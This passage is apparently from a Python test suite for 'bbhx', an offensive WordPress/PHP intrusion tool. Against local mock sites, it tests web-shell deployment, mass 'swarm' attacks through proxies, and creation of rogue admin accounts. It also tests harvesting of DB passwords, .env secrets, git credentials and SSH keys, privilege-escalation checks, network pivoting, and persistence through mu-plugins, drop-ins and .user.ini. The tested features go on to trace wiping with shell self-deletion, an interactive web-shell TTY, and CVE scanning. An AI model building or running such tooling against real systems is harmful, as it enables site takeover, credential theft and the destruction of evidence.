            {"target": "http://t1", "ok": True, "proxy": None, "engine": {
                "shell": {"url": "http://t1/x.php"}, "wpadmin": {"user_login": "bbhx_abc123"},
                "stack_hits": [{"id": "CVE-1", "cve": "CVE-1, CVE-2"}, {"target": "PHP 8.4.26"}]}},
            {"target": "http://t2", "ok": False, "proxy": "http://p:1", "error": "x",
             "attempt_history": [{"proxy": "http://p:1", "ok": False}, {"proxy": "http://p:2", "ok": True}]},
            {"target": "http://t2", "ok": True, "proxy": "http://p:2", "engine": {}},
        ]
        sh, ad = swarm_mod.extract_findings(syn)
        vt = swarm_mod.extract_vuln_targets(syn)
        ps = {x["proxy"]: x for x in swarm_mod.proxy_usage_stats(syn)}
        ext_ok = (("http://t1", "http://t1/x.php") in sh and ("http://t1", "bbhx_abc123") in ad
                  and len(vt) == 1 and vt[0][0] == "http://t1" and vt[0][1] == 2
                  and ps["http://p:1"]["fail"] == 1 and ps["http://p:2"]["ok"] >= 1
                  and ps["http://p:2"]["fail"] == 0)
        check("swarm extract findings (shell/admin/vuln) + stat proxy", ext_ok,
              f"shells={sh} admins={ad} vulns={vt} stats={ps}")

        # 8g. target mati -> baris ok=false, error jelas, exit 1
        dead_site = free_port()
        jl4 = os.path.join(swarm_tmp, "dead.jsonl")
        rc, out, err, ms = run_cli(["swarm", "-u", f"http://127.0.0.1:{dead_site}", "-a", "stack",
                                    "--workers", "1", "--jsonl", jl4, "--timeout", "3",
                                    "--no-color"], timeout=90)
        rows4 = []
        if os.path.isfile(jl4):
            with open(jl4, "r", encoding="utf-8") as fh:
                rows4 = [json.loads(x) for x in fh if x.strip()]
        r4 = rows4[0] if rows4 else {}
        dead_ok = (rc == 1 and len(rows4) == 1 and r4.get("ok") is False
                   and r4.get("exit") == 1 and bool(r4.get("error"))
                   and "diproses=1 ok=0 gagal=1" in out)
        check("swarm target mati: ok=false, exit 1, ringkasan gagal=1", dead_ok,
              f"exit={rc} rows={len(rows4)} err={str(r4.get('error'))[:80]}")

        # 8h. parse_swarm_args: opsi invalid ditolak (unit)
        bad_cases = [["--lane", "ngawur"], ["--workers", "0"], ["--workers", "abc"],
                     ["--retries", "0"], ["--timeout"], ["--bogus"]]
        bad_ok = True
        bad_detail = []
        for argv in bad_cases:
            try:
                swarm_mod.parse_swarm_args(argv)
                bad_ok = False
                bad_detail.append(f"lolos:{argv}")
            except swarm_mod.SwarmArgError:
                pass
        try:
            swarm_mod._read_list_file(os.path.join(swarm_tmp, "gak-ada.txt"))
            bad_ok = False
            bad_detail.append("file hilang lolos")
        except swarm_mod.SwarmArgError:
            pass
        check("swarm parse args: --lane/--workers/--retries/--timeout/opsi asing/file hilang ditolak",
              bad_ok, "; ".join(bad_detail))

        # ---- 9. post-exploit (harvest/privesc/pivot/persist/cleanup/wipe) via php -S + payload shell v4
        php = find_php()
        if php:
            post_site = os.path.join(post_tmp, "site")
            os.makedirs(os.path.join(post_site, "wp-content", "mu-plugins"), exist_ok=True)
            os.makedirs(os.path.join(post_site, ".git"), exist_ok=True)
            with open(os.path.join(post_site, "wp-config.php"), "w", encoding="utf-8") as fh:
                fh.write("<?php\ndefine('DB_NAME','wptest');\ndefine('DB_USER','u');\ndefine('DB_PASSWORD','p');"
                         "define('DB_HOST','127.0.0.1');\n$table_prefix='wp_';\n/* That's all, stop editing! */\n")
            with open(os.path.join(post_site, ".env"), "w", encoding="utf-8") as fh:
                fh.write("APP_ENV=prod\nSTRIPE_SECRET=sk_test_abc\n")
            with open(os.path.join(post_site, ".git", "config"), "w", encoding="utf-8") as fh:
                fh.write('[remote "origin"]\n\turl = https://user:p4ss@github.com/org/repo.git\n')
            with open(os.path.join(post_site, "id_rsa"), "w", encoding="utf-8") as fh:
                fh.write("-----BEGIN OPENSSH PRIVATE KEY-----\nabc\n-----END OPENSSH PRIVATE KEY-----\n")
            with open(os.path.join(post_site, "backup.sql"), "w", encoding="utf-8") as fh:
                fh.write("SELECT 1;\n")
            with open(os.path.join(post_site, "extra.txt"), "w", encoding="utf-8") as fh:
                fh.write("x")
            p_site_php = post_site.replace("\\", "/") + "/shell.php"
            gen_code = ("require " + json.dumps(os.path.join(ROOT, "lib", "core.php").replace("\\", "/")) + ";"
                        "require " + json.dumps(os.path.join(ROOT, "lib", "shell.php").replace("\\", "/")) + ";"
                        "file_put_contents(" + json.dumps(p_site_php) + ", shell_code(''));")
            subprocess.run([php, "-r", gen_code], cwd=ROOT, capture_output=True, timeout=30)
            post_port = free_port()
            php_srv_proc = subprocess.Popen(
                [php, "-S", f"127.0.0.1:{post_port}", "-t", post_site], cwd=post_site,
                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            ready = False
            for _ in range(60):
                try:
                    s = socket.create_connection(("127.0.0.1", post_port), timeout=0.2)
                    s.close()
                    ready = True
                    break
                except OSError:
                    time.sleep(0.1)
            post_url = f"http://127.0.0.1:{post_port}"
            post_shell = post_url + "/shell.php"

            def post_action(action: str, extra: list[str] | None = None, timeout: int = 60) -> tuple[int, dict | None, str]:
                rc0, out0, err0, _ = run_cli(
                    ["wp", "-u", post_url, action, "--shell-url", post_shell, "--json", "--timeout", "20"] + (extra or []),
                    timeout=timeout)
                return rc0, parse_json(out0), out0 or err0

            if not ready or not os.path.isfile(os.path.join(post_site, "shell.php")):
                check("post-exploit: php -S + payload shell v4 siap", False, f"ready={ready} php={php}")
            else:
                rc_h, jh, _ = post_action("harvest")
                hv = (jh or {}).get("harvest") or {}
                hpaths = [str(e.get("path", "")).replace("\\", "/") for e in (hv.get("env") or [])]
                kpaths = [str(e.get("path", "")).replace("\\", "/") for e in (hv.get("keys") or [])]
                g0 = (hv.get("git") or [{}])[0]
                harvest_ok = (rc_h == 0 and (jh or {}).get("ok") is True and hv.get("ok") is True
                              and bool((hv.get("wp_config") or {}).get("found"))
                              and (hv.get("wp_config") or {}).get("table_prefix") == "wp_"
                              and ((hv.get("wp_config") or {}).get("secrets") or {}).get("DB_PASSWORD") == "p"
                              and len(hpaths) == 1 and hpaths[0].endswith("/.env")
                              and (hv.get("env") or [{}])[0].get("vars", {}).get("STRIPE_SECRET") == "sk_test_abc"
                              and bool(g0.get("has_credentials")) and "user:***@" in ",".join(g0.get("remotes") or [])
                              and "p4ss" not in ",".join(g0.get("remotes") or [])
                              and len(kpaths) == 1 and bool((hv.get("keys") or [{}])[0].get("private"))
                              and any(str(b.get("path", "")).replace("\\", "/").endswith("/backup.sql") for b in (hv.get("backups") or [])))
                check("post-exploit harvest: wp-config/DB secrets, .env, .git creds (dimask), key, backup", harvest_ok,
                      f"exit={rc_h} ok={(jh or {}).get('ok')} env={hpaths} keys={kpaths} git={g0.get('remotes')}")

                rc_p, jp, _ = post_action("privesc")
                pv = (jp or {}).get("privesc") or {}
                privesc_ok = (rc_p == 0 and (jp or {}).get("ok") is True and bool(pv.get("user"))
                              and "wp-config.php writable (bisa edit define / inject)" in (pv.get("potentials") or [])
                              and isinstance(pv.get("suid"), list) and isinstance(pv.get("env_secrets"), dict))
                check("post-exploit privesc: user + checklist + wp-config writable", privesc_ok,
                      f"exit={rc_p} ok={(jp or {}).get('ok')} user={pv.get('user')} pot={pv.get('potentials')}")

                rc_v, jv, _ = post_action("pivot", ["--ports", "1", "--no-meta"], timeout=60)
                vv = (jv or {}).get("pivot") or {}
                pivot_ok = (rc_v == 0 and (jv or {}).get("ok") is True
                            and "127.0.0.1" in (vv.get("targets") or []) and vv.get("ports") == [1]
                            and isinstance(vv.get("open"), list) and isinstance(vv.get("metadata"), list)
                            and vv.get("metadata") == [] and "elapsed_ms" in vv)
                check("post-exploit pivot (--ports 1 --no-meta): loopback scan + struktur JSON", pivot_ok,
                      f"exit={rc_v} ok={(jv or {}).get('ok')} targets={vv.get('targets')} open={vv.get('open')}")

                rc_pe, jpe, _ = post_action("persist", ["--op", "mu,dropin,ini"])
                pev = (jpe or {}).get("persist") or {}
                modes = {it.get("mode"): bool(it.get("ok")) for it in (pev.get("installed") or [])}
                mu_f = os.path.join(post_site, "wp-content", "mu-plugins", "bbhx-persist.php")
                dp_f = os.path.join(post_site, "wp-content", "advanced-cache.php")
                ini_f = os.path.join(post_site, ".user.ini")
                persist_ok = (rc_pe == 0 and (jpe or {}).get("ok") is True and pev.get("ok") is True
                              and modes.get("mu") and modes.get("dropin") and modes.get("user.ini")
                              and os.path.isfile(mu_f) and os.path.isfile(dp_f) and os.path.isfile(ini_f)
                              and "bbhx-persist" in open(dp_f, encoding="utf-8").read()
                              and "auto_prepend_file=" in open(ini_f, encoding="utf-8").read())
                check("post-exploit persist (--op mu,dropin,ini): mu-plugin + drop-in + .user.ini", persist_ok,
                      f"exit={rc_pe} ok={(jpe or {}).get('ok')} modes={modes}")

                rc_c0, jc0, _ = post_action("cleanup")
                cleanup_guard_ok = (rc_c0 == 1 and (jc0 or {}).get("ok") is False
                                    and "--force" in ((jc0 or {}).get("error") or "")
                                    and os.path.isfile(mu_f))
                rc_c, jc, _ = post_action("cleanup", ["--force", "--paths", "extra.txt"])
                cv = (jc or {}).get("cleanup") or {}
                cwhat = {it.get("what"): bool(it.get("ok")) for it in (cv.get("items") or [])}
                cleanup_ok = (cleanup_guard_ok and rc_c == 0 and (jc or {}).get("ok") is True and cv.get("ok") is True
                              and cv.get("failed") == 0 and not cv.get("wipe")
                              and not os.path.exists(mu_f) and not os.path.exists(dp_f) and not os.path.exists(ini_f)
                              and not os.path.exists(os.path.join(post_site, "extra.txt"))
                              and cwhat.get("mu-plugin") and cwhat.get("dropin") and cwhat.get("user.ini") and cwhat.get("file"))
                check("post-exploit cleanup: tanpa --force ditolak; --force hapus persist + --paths", cleanup_ok,
                      f"guard=exit{rc_c0}/{(jc0 or {}).get('ok')}/{(jc0 or {}).get('error')} exit={rc_c} what={cwhat}")

                rc_w, jw, _ = post_action("wipe", ["--force"])
                wv = (jw or {}).get("wipe") or {}
                wipe_ok = (rc_w == 0 and (jw or {}).get("ok") is True and wv.get("ok") is True
                           and wv.get("wipe") is True and wv.get("self_deleted") is True
                           and not os.path.exists(os.path.join(post_site, "shell.php")))
                check("post-exploit wipe --force: self_deleted=true + shell.php terhapus", wipe_ok,
                      f"exit={rc_w} ok={(jw or {}).get('ok')} self_deleted={wv.get('self_deleted')}")

                # ---- 9b. auto mode: default aman, --auto-full, --auto-cleanup, --auto-wipe, fallback cross-lane
                gen_auto = ("require " + json.dumps(os.path.join(ROOT, "lib", "core.php").replace("\\", "/")) + ";"
                            "require " + json.dumps(os.path.join(ROOT, "lib", "shell.php").replace("\\", "/")) + ";"
                            "file_put_contents(" + json.dumps(p_site_php) + ", shell_code(''));")
                subprocess.run([php, "-r", gen_auto], cwd=ROOT, capture_output=True, timeout=30)
                with open(os.path.join(post_site, "index.php"), "w", encoding="utf-8") as fh:
                    fh.write("<?php header('Content-Type: text/html'); ?><html><head><meta name=\"generator\" "
                             "content=\"WordPress 7.2\"></head><body><link rel=stylesheet href=\"/wp-content/a.css\">x</body></html>")
                with open(os.path.join(post_site, "extra.txt"), "w", encoding="utf-8") as fh:
                    fh.write("x")
                mu_a = os.path.join(post_site, "wp-content", "mu-plugins", "bbhx-persist.php")
                extra_a = os.path.join(post_site, "extra.txt")

                def auto_action(extra: list[str], timeout: int = 120) -> tuple[int, dict | None]:
                    rc0, out0, err0, _ = run_cli(
                        ["wp", "-u", post_url, "auto", "--shell-url", post_shell, "--json", "--timeout", "20"] + extra,
                        timeout=timeout)
                    return rc0, parse_json(out0)

                # 9b-1. default aman (non-destruktif)
                rc_a, ja = auto_action([])
                av = (ja or {}).get("auto") or {}
                ast = {s.get("stage"): s.get("status") for s in (av.get("stages") or [])}
                auto_safe_ok = (rc_a == 0 and (ja or {}).get("ok") is True and av.get("ok") is True
                                and av.get("full") is False and av.get("cleanup") is False and av.get("wipe") is False
                                and ast.get("inject") == "ok" and ast.get("info") == "ok" and ast.get("cmd") == "ok"
                                and not any(k in ast for k in ("harvest", "wpadmin", "persist", "dump", "upgrade", "cleanup", "wipe"))
                                and not os.path.exists(mu_a)
                                and (av.get("shell") or {}).get("url") == post_shell
                                and (ja or {}).get("auto_cmd", {}).get("cmd") == "whoami")
                check("auto default aman: --shell-url -> info + cmd saja (tanpa harvest/wpadmin/persist)", auto_safe_ok,
                      f"exit={rc_a} ok={(ja or {}).get('ok')} stages={ast}")

                # 9b-2. --auto-full + --auto-cleanup
                rc_b, jb = auto_action(["--auto-full", "--auto-cleanup", "--paths", "extra.txt"])
                bv = (jb or {}).get("auto") or {}
                bst = {s.get("stage"): s.get("status") for s in (bv.get("stages") or [])}
                bh = (jb or {}).get("harvest") or {}
                bp = (jb or {}).get("persist") or {}
                auto_full_ok = (rc_b == 0 and (jb or {}).get("ok") is True and bv.get("ok") is True
                                and bv.get("full") is True and bv.get("cleanup") is True and bv.get("wipe") is False
                                and bst.get("upgrade") == "skip" and bst.get("harvest") == "ok"
                                and bst.get("wpadmin") in ("ok", "fail") and bst.get("persist") == "ok"
                                and bst.get("dump") == "skip" and bst.get("cmd") == "ok" and bst.get("cleanup") == "ok"
                                and bh.get("ok") is True and bool((bh.get("wp_config") or {}).get("found"))
                                and "bbhx-persist.php" in str(bp.get("path", ""))
                                and not os.path.exists(mu_a) and not os.path.exists(extra_a))
                check("auto --auto-full --auto-cleanup: harvest + wpadmin + persist(mu) + cleanup, tanpa dump", auto_full_ok,
                      f"exit={rc_b} ok={(jb or {}).get('ok')} stages={bst} persist={bp.get('path')}")

                # 9b-3. fallback php2shell -> wp auto (target WP + php2shell gagal di gate/profile)
                rc_f, out_f, err_f, _ = run_cli(["php2shell", "-u", post_url, "--shell-url", post_shell,
                                                 "--json", "--timeout", "20"], timeout=120)
                jf = parse_json(out_f) or {}
                afv = jf.get("auto") or {}
                fb = afv.get("fallback") or {}
                fb_ok = (rc_f == 0 and jf.get("ok") is True and (jf.get("php2shell") or {}).get("ok") is False
                         and afv.get("ok") is True and fb.get("from") == "php2shell" and fb.get("to") == "wp"
                         and fb.get("ok") is True and (afv.get("shell") or {}).get("url") == post_shell)
                check("fallback php2shell -> wp auto: gate/profile gagal + target WP -> auto sukses", fb_ok,
                      f"exit={rc_f} ok={jf.get('ok')} fallback={fb} p2s={(jf.get('php2shell') or {}).get('stage')}")

                rc_n, out_n, _, _ = run_cli(["php2shell", "-u", post_url, "--shell-url", post_shell, "--no-fallback",
                                             "--json", "--timeout", "20"], timeout=60)
                jn = parse_json(out_n) or {}
                fb_no_ok = (rc_n == 1 and jn.get("ok") is False and "auto" not in jn
                            and (jn.get("php2shell") or {}).get("ok") is False)
                check("--no-fallback: php2shell gagal tidak fallback ke wp auto (exit 1)", fb_no_ok,
                      f"exit={rc_n} ok={jn.get('ok')} keys_auto={'auto' in jn}")

                # 9b-4. fallback wp -> php2shell: profil cocok tapi tanpa --probe / --cmd+--fetch -> skip (aman)
                rc_w2, out_w2, _, _ = run_cli(["wp", "-u", php_url, "auto", "--workers", "1", "--retries", "1",
                                               "--json", "--timeout", "5"], timeout=180)
                jw2 = parse_json(out_w2) or {}
                awv = jw2.get("auto") or {}
                wfb = awv.get("fallback") or {}
                wst = {s.get("stage"): s.get("status") for s in (awv.get("stages") or [])}
                fb_skip_ok = (rc_w2 == 1 and jw2.get("ok") is False and wfb.get("from") == "wp"
                              and wfb.get("to") == "php2shell" and wfb.get("skipped") is True
                              and wfb.get("ok") is False and wst.get("fallback_php2shell") == "skip"
                              and "php2shell" not in jw2)
                check("fallback wp -> php2shell: profil cocok tapi tanpa --probe/--cmd+--fetch -> skip", fb_skip_ok,
                      f"exit={rc_w2} ok={jw2.get('ok')} fallback={wfb} stages={wst}")

                # 9b-5. --auto-full --auto-wipe: jejak + shell sendiri dihapus, laporan tetap sukses
                rc_wi, jwi = auto_action(["--auto-full", "--auto-wipe"])
                wiv = (jwi or {}).get("auto") or {}
                wist = {s.get("stage"): s.get("status") for s in (wiv.get("stages") or [])}
                wipe_detail = str(next((s.get("detail") for s in (wiv.get("stages") or [])
                                        if s.get("stage") == "wipe"), ""))
                auto_wipe_ok = (rc_wi == 0 and (jwi or {}).get("ok") is True and wiv.get("ok") is True
                                and wiv.get("wipe") is True and wist.get("wipe") == "ok"
                                and "self_deleted=ya" in wipe_detail
                                and not os.path.exists(os.path.join(post_site, "shell.php"))
                                and not os.path.exists(mu_a)
                                and (jwi.get("shell") or {}).get("url") == post_shell
                                and (wiv.get("shell") or {}).get("url") == post_shell)
                check("auto --auto-full --auto-wipe: wipe --force hapus shell + persist, JSON tetap ok", auto_wipe_ok,
                      f"exit={rc_wi} ok={(jwi or {}).get('ok')} stages={wist}")
        else:
            print("[SKIP] post-exploit: PHP gak ketemu")

        # ---- 10. tty Python (dummy shell handler)
        sys.path.insert(0, ROOT)
        from bbhxlib import tty as tty_mod  # noqa: E402

        rc, out, err, ms = run_cli(["tty", "--help"], timeout=30)
        check("tty --help", rc == 0 and "bbhx tty" in out and "--cmd" in out and "--shell" in out, f"exit={rc}")

        rc, out, err, ms = run_cli(["tty", "-u", shell_base, "--shell", shell_url, "--cmd", "echo TTY_OK",
                                    "--no-color"], timeout=30)
        check("tty --cmd: verify shell + jalanin satu command", rc == 0 and "TTY_OK" in out,
              f"exit={rc} out={out.strip()[:80]} err={err.strip()[:80]}")

        up_f = os.path.join(post_tmp, "up.txt").replace("\\", "/")
        down_f = os.path.join(post_tmp, "down.bin").replace("\\", "/")
        hist_f = os.path.join(post_tmp, "tty_hist.txt").replace("\\", "/")
        with open(up_f, "w", encoding="utf-8") as fh:
            fh.write("UPLOAD-DATA-42")
        tty_in = ("echo halo tty\n"
                  f"upload {up_f} /tmp/remote\n"
                  f"download /etc/motd {down_f}\n"
                  "cd /srv/www\n"
                  "pwd\n"
                  "history\n"
                  "exit\n")
        up0 = len(shell_srv.uploads)  # type: ignore[attr-defined]
        rc, out, err, ms = run_cli(["tty", "-u", shell_base, "--shell", shell_url, "--no-raw",
                                    "--history", hist_f, "--no-color"], input_text=tty_in, timeout=60)
        ups = shell_srv.uploads[up0:]  # type: ignore[attr-defined]
        down_data = open(down_f, "rb").read() if os.path.isfile(down_f) else b""
        hist_txt = open(hist_f, encoding="utf-8").read() if os.path.isfile(hist_f) else ""
        pipe_ok = (rc == 0 and "halo tty" in out
                   and len(ups) == 1 and ups[0].get("name") == "up.txt" and ups[0].get("size") == 14
                   and ups[0].get("dir") == "/tmp/remote" and "up.txt -> /tmp/remote/up.txt" in out
                   and down_data == b"REMOTE-BYTES:/etc/motd" and "down.bin" in out
                   and "/srv/www" in out and "bye" in out
                   and "echo halo tty" in hist_txt and "cd /srv/www" in hist_txt)
        check("tty interaktif (pipe): cd persisten, upload multipart, download, history, exit", pipe_ok,
              f"exit={rc} uploads={ups} down={down_data[:30]!r} hist_lines={len(hist_txt.splitlines())}")

        # state file -> shell.url (tanpa --shell)
        sf = tty_mod.state_file(shell_base)
        state_file_cleanup.append(sf)
        with open(sf, "w", encoding="utf-8") as fh:
            json.dump({"shell": {"url": shell_url}}, fh)
        rc, out, err, ms = run_cli(["tty", "-u", shell_base, "--cmd", "echo STATE_OK", "--no-color"], timeout=30)
        check("tty resolve shell dari state file (shell.url)", rc == 0 and "STATE_OK" in out,
              f"exit={rc} out={out.strip()[:60]} err={err.strip()[:80]}")

        dead_tty = free_port()
        rc, out, err, ms = run_cli(["tty", "--shell", f"http://127.0.0.1:{dead_tty}/shell.php", "--cmd", "id",
                                    "--retries", "1", "--timeout", "1", "--no-color"], timeout=30)
        check("tty shell mati: exit 1 + pesan jelas", rc == 1 and "tty:" in err and "gak merespons" in err,
              f"exit={rc} err={err.strip()[:100]}")

        bad_tty = 0
        for argv in (["--timeout", "abc"], ["--os", "ngawur"], ["--bogus"], ["--retries", "0"], ["--shell"]):
            try:
                tty_mod.parse_tty_args(argv)
                bad_tty += 1
            except tty_mod.TtyArgError:
                pass
        unit_ok = (bad_tty == 0 and tty_mod._extract_path("pwd: /x\n/home/u\n") == "/home/u"
                   and tty_mod._extract_path("'pwd' is not recognized\r\nC:\\Users\\x\r\n") == "C:\\Users\\x"
                   and tty_mod._extract_path("sh: cd: no such file") == "")
        check("tty unit: parse arg invalid ditolak + _extract_path posix/win", unit_ok, f"bad_lolos={bad_tty}")

        # ---- 11. report HTML (stdlib-only) dari JSONL swarm + JSON engine mentah
        sys.path.insert(0, ROOT)
        from bbhxlib import report as report_mod  # noqa: E402
        rep_tmp = tempfile.mkdtemp(prefix="bbhx_report_")
        rep_in = os.path.join(rep_tmp, "hasil.jsonl")
        rep_out = os.path.join(rep_tmp, "sub", "laporan.html")
        xss_target = "http://evil.test/<script>alert(1)</script>"
        with open(rep_in, "w", encoding="utf-8") as fh:
            fh.write(json.dumps({
                "target": "http://good.test", "lane": "wp", "action": "auto", "ok": True, "exit": 0,
                "proxy": "http://p:1", "error": None, "elapsed_ms": 1500,
                "engine": {
                    "tool": {"name": "bbhx"}, "ok": True, "action": "auto", "lane": "wp", "target": "http://good.test",
                    "shell": {"url": "http://good.test/x.php", "type": "activitypub"},
                    "wpadmin": {"user_login": "bbhx_admin"}, "wp2shell": {"user": "bbhx_second"},
                    "vuln_hits": [{"id": "gravityforms", "cve": "CVE-2026-19513, CVE-2026-121566"}],
                    "auto": {"stages": [{"stage": "scan", "status": "ok"}, {"stage": "inject", "status": "ok"},
                                        {"stage": "cmd", "status": "ok"}]},
                },
            }) + "\n")
            fh.write(json.dumps({
                "target": xss_target, "lane": "wp", "action": "auto", "ok": False, "exit": 1,
                "proxy": None, "error": "boom <img src=x onerror=alert(1)>", "elapsed_ms": 300,
                "engine": {"ok": False, "action": "auto", "target": xss_target,
                           "wp_pass": "S3cretPass!", "wp_user": "admin", "note": "catatan-biasa",
                           "key": "panelKey123"},
            }) + "\n")
            fh.write(json.dumps({
                "tool": {"name": "bbhx"}, "ok": True, "action": "cmd", "lane": "wp",
                "target": "http://raw.test", "shell": {"url": "http://raw.test/s.php"},
                "elapsed_ms": 1200, "http": {"proxy": "http://p:2"},
            }) + "\n")
            fh.write("bukan json\n")
        rc, out, err, _ = run_cli(["report", rep_in, "-o", rep_out, "--title", "Uji <Laporan>", "--json"], timeout=60)
        jr = parse_json(out) or {}
        html_txt = ""
        if os.path.isfile(rep_out):
            with open(rep_out, "r", encoding="utf-8") as fh:
                html_txt = fh.read()
        rep_ok = (
            rc == 0 and jr.get("ok") is True and jr.get("rows") == 3 and jr.get("targets") == 3
            and jr.get("ok_count") == 2 and jr.get("fail_count") == 1 and jr.get("skipped_lines") == 1
            and ["http://good.test", "http://good.test/x.php"] in jr.get("shells", [])
            and ["http://raw.test", "http://raw.test/s.php"] in jr.get("shells", [])
            and ["http://good.test", "bbhx_admin"] in jr.get("admins", [])
            and ["http://good.test", "bbhx_second"] in jr.get("admins", [])
            and any(v[0] == "http://good.test" and v[1] == 1 and "CVE-2026-19513" in v[2] for v in jr.get("vulns", []))
            and len(jr.get("proxies", [])) == 2
            and html_txt.startswith("<!doctype html>") and "<style>" in html_txt
            and "<title>Uji &lt;Laporan&gt;</title>" in html_txt
            and "&lt;script&gt;alert(1)&lt;/script&gt;" in html_txt
            and "<script>alert(1)</script>" not in html_txt
            and "<img src=x onerror=alert(1)>" not in html_txt
            and "http://good.test/x.php" in html_txt and "bbhx_admin" in html_txt and "CVE-2026-19513" in html_txt
            and "S3cretPass!" not in html_txt and "panelKey123" not in html_txt
            and "&quot;wp_pass&quot;: &quot;***&quot;" in html_txt and "&quot;key&quot;: &quot;***&quot;" in html_txt
            and "&quot;note&quot;: &quot;catatan-biasa&quot;" in html_txt
            and "scan:ok" in html_txt and "<details>" in html_txt
        )
        check("report HTML: JSONL swarm + JSON engine mentah + baris invalid dilewati, ringkasan JSON, XSS di-escape, rahasia dimask",
              rep_ok, f"exit={rc} rows={jr.get('rows')} targets={jr.get('targets')} ok={jr.get('ok_count')} "
                      f"fail={jr.get('fail_count')} shells={len(jr.get('shells', []))} admins={len(jr.get('admins', []))} "
                      f"proxies={len(jr.get('proxies', []))} html={len(html_txt)} err={err.strip()[:80]}")
        rep_out2 = os.path.join(rep_tmp, "laporan2.html")
        rc2, out2, err2, _ = run_cli(["report", rep_in, "-o", rep_out2, "--no-raw", "--no-color"], timeout=60)
        html2 = ""
        if os.path.isfile(rep_out2):
            with open(rep_out2, "r", encoding="utf-8") as fh:
                html2 = fh.read()
        rep_out2b = os.path.join(rep_tmp, "laporan2b.html")
        rc2b, out2b, err2b, _ = run_cli(["report", rep_in, "-o", rep_out2b, "--no-redact", "--no-color"], timeout=60)
        html2b = ""
        if os.path.isfile(rep_out2b):
            with open(rep_out2b, "r", encoding="utf-8") as fh:
                html2b = fh.read()
        rep_ok2 = (rc2 == 0 and "report ditulis" in out2 and "<details>" not in html2
                   and "S3cretPass!" not in html2
                   and rc2b == 0 and "<details>" in html2b
                   and "S3cretPass!" in html2b and "panelKey123" in html2b)
        miss = os.path.join(rep_tmp, "tidak-ada.jsonl")
        bad_rep_in = os.path.join(rep_tmp, "invalid.jsonl")
        with open(bad_rep_in, "w", encoding="utf-8") as fh:
            fh.write("bukan json\n{}\n")
        rc3, out3, err3, _ = run_cli(["report", miss, "-o", rep_out2], timeout=30)
        rc4, out4, err4, _ = run_cli(["report", bad_rep_in, "-o", rep_out2], timeout=30)
        rc5, out5, err5, _ = run_cli(["report", "--help"], timeout=30)
        rep_ok3 = (rc3 == 1 and "tidak ditemukan" in err3 and rc4 == 1 and "tidak ada baris" in err4
                   and rc5 == 0 and "bbhx report" in out5 and "--no-redact" in out5
                   and report_mod.redact_secrets({"a": {"wp_pass": "x", "user": "u"}, "key": "k", "ok": 1})
                   == {"a": {"wp_pass": "***", "user": "u"}, "key": "***", "ok": 1})
        check("report: --no-raw/--no-redact, file hilang/input invalid exit 1, --help, redact_secrets unit",
              rep_ok2 and rep_ok3,
              f"rc2={rc2} no_raw={('<details>' not in html2)} rc3={rc3} rc4={rc4} rc5={rc5}")
        shutil.rmtree(rep_tmp, ignore_errors=True)

        # ---- 12. GF CVE-2026-121566/118130 + scanner (.env/.git/.sql/pingback) via php -S mock
        if php:
            gf_site = os.path.join(gf_tmp, "site")
            os.makedirs(os.path.join(gf_site, "wp-content", "plugins", "gravityforms"), exist_ok=True)
            os.makedirs(os.path.join(gf_site, ".git"), exist_ok=True)
            with open(os.path.join(gf_site, "index.html"), "w", encoding="utf-8") as fh:
                fh.write('<html><head><meta name="generator" content="WordPress 7.2" /></head><body>'
                         'wp-includes <link href="/wp-content/plugins/gravityforms/x.css"></body></html>')
            with open(os.path.join(gf_site, ".env"), "w", encoding="utf-8") as fh:
                fh.write("APP_ENV=prod\nDB_PASSWORD=sup3r\n")
            with open(os.path.join(gf_site, ".git", "HEAD"), "w", encoding="utf-8") as fh:
                fh.write("ref: refs/heads/main\n")
            with open(os.path.join(gf_site, ".git", "config"), "w", encoding="utf-8") as fh:
                fh.write("[core]\n\trepositoryformatversion = 0\n")
            with open(os.path.join(gf_site, "dump.sql"), "w", encoding="utf-8") as fh:
                fh.write("-- MySQL dump\nCREATE TABLE wp_posts (id int);\nINSERT INTO wp_posts VALUES (1);\n")
            with open(os.path.join(gf_site, "wp-content", "plugins", "gravityforms", "change_log.txt"), "w", encoding="utf-8") as fh:
                fh.write("### 3.2.2 | 2026-11-05\n- stuff\n### 3.2.1 | 2026-10-01\n")
            with open(os.path.join(gf_site, "xmlrpc.php"), "w", encoding="utf-8") as fh:
                fh.write('<?xml version="1.0"?><methodResponse><params><param><value><string>XML-RPC</string></value></param></params></methodResponse>')
            gf_port = free_port()
            gf_proc = subprocess.Popen([php, "-S", f"127.0.0.1:{gf_port}", "-t", gf_site], cwd=gf_site,
                                       stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            gf_ready = False
            for _ in range(60):
                try:
                    s = socket.create_connection(("127.0.0.1", gf_port), timeout=0.2)
                    s.close()
                    gf_ready = True
                    break
                except OSError:
                    time.sleep(0.1)
            gf_url = f"http://127.0.0.1:{gf_port}"
            rc12, out12, err12, ms12 = run_cli(["scan", "-u", gf_url, "--json", "--timeout", "20"], timeout=180)
            j12 = parse_json(out12)
            misc12 = (j12 or {}).get("checks") or {}
            vulns12 = (j12 or {}).get("vulns") or []
            gf_cves12 = " ".join(str(v.get("cve", "")) for v in vulns12 if str(v.get("target", "")).startswith("gravityforms"))
            ok12 = (rc12 == 0 and j12 is not None and gf_ready
                    and misc12.get("env") is True and misc12.get("git") is True
                    and "dump.sql" in (misc12.get("sql") or [])
                    and misc12.get("pingback") is True
                    and "CVE-2026-121566" in gf_cves12 and "CVE-2026-118130" not in gf_cves12)
            check("scan: .env/.git/.sql bocor + pingback + vuln gravityforms 121566 (3.2.2; 118130 fixed 3.2.2)", ok12,
                  f"exit={rc12} ready={gf_ready} env={misc12.get('env')} git={misc12.get('git')} "
                  f"sql={misc12.get('sql')} pb={misc12.get('pingback')} gf=[{gf_cves12}] err={err12.strip()[:80]}")
            with open(os.path.join(gf_site, "wp-content", "plugins", "gravityforms", "change_log.txt"), "w", encoding="utf-8") as fh:
                fh.write("### 3.2.1 | 2026-10-01\n- stuff\n### 3.2.0 | 2026-09-01\n")
            rc12b, out12b, err12b, ms12b = run_cli(["scan", "-u", gf_url, "--json", "--timeout", "20"], timeout=180)
            j12b = parse_json(out12b)
            vulns12b = (j12b or {}).get("vulns") or []
            gf_cves12b = " ".join(str(v.get("cve", "")) for v in vulns12b if str(v.get("target", "")).startswith("gravityforms"))
            ok12b = (rc12b == 0 and j12b is not None
                     and "CVE-2026-121566" in gf_cves12b and "CVE-2026-118130" in gf_cves12b
                     and "CVE-2026-19513" in gf_cves12b)
            check("scan: vuln gravityforms 3.2.1 kena 121566+118130+19513", ok12b,
